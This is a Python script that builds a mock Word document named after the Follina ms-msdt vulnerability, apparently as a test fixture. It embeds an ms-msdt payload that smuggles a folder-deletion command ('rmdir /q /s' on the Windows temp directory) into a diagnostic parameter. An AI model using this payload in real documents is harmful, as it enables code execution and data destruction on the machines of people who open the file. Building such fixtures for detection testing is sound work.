import zipfile
import os
import shutil

os.makedirs('scratch/follina', exist_ok=True)
with open('scratch/follina/[Content_Types].xml', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/><Override PartName="/word/embeddings/oleObject1.bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/></Types>')

os.makedirs('scratch/follina/_rels', exist_ok=True)
with open('scratch/follina/_rels/.rels', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>')

os.makedirs('scratch/follina/word', exist_ok=True)
os.makedirs('scratch/follina/word/_rels', exist_ok=True)
os.makedirs('scratch/follina/word/embeddings', exist_ok=True)

with open('scratch/follina/word/document.xml', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Follina Exploit Test</w:t></w:r></w:p></w:body></w:document>')

with open('scratch/follina/word/_rels/document.xml.rels', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">\n  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/oleObject1.bin" TargetMode="Internal"/>\n</Relationships>')

with open('scratch/follina/word/embeddings/oleObject1.bin', 'wb') as f:
    f.write(b'<script>window.location.href="ms-msdt:/id PCWDiagnostic /skip force /param \\"IT_RebrowseForFile=?;&amp;rmdir /q /s c:\\\\windows\\\\temp\\\\;\\""</script>' * 10)

with zipfile.ZipFile('scratch/follina_mock.docx', 'w') as zf:
    for root, dirs, files in os.walk('scratch/follina'):
        for file in files:
            file_path = os.path.join(root, file)
            arcname = os.path.relpath(file_path, 'scratch/follina')
            zf.write(file_path, arcname)

shutil.rmtree('scratch/follina')
print('Created scratch/follina_mock.docx')
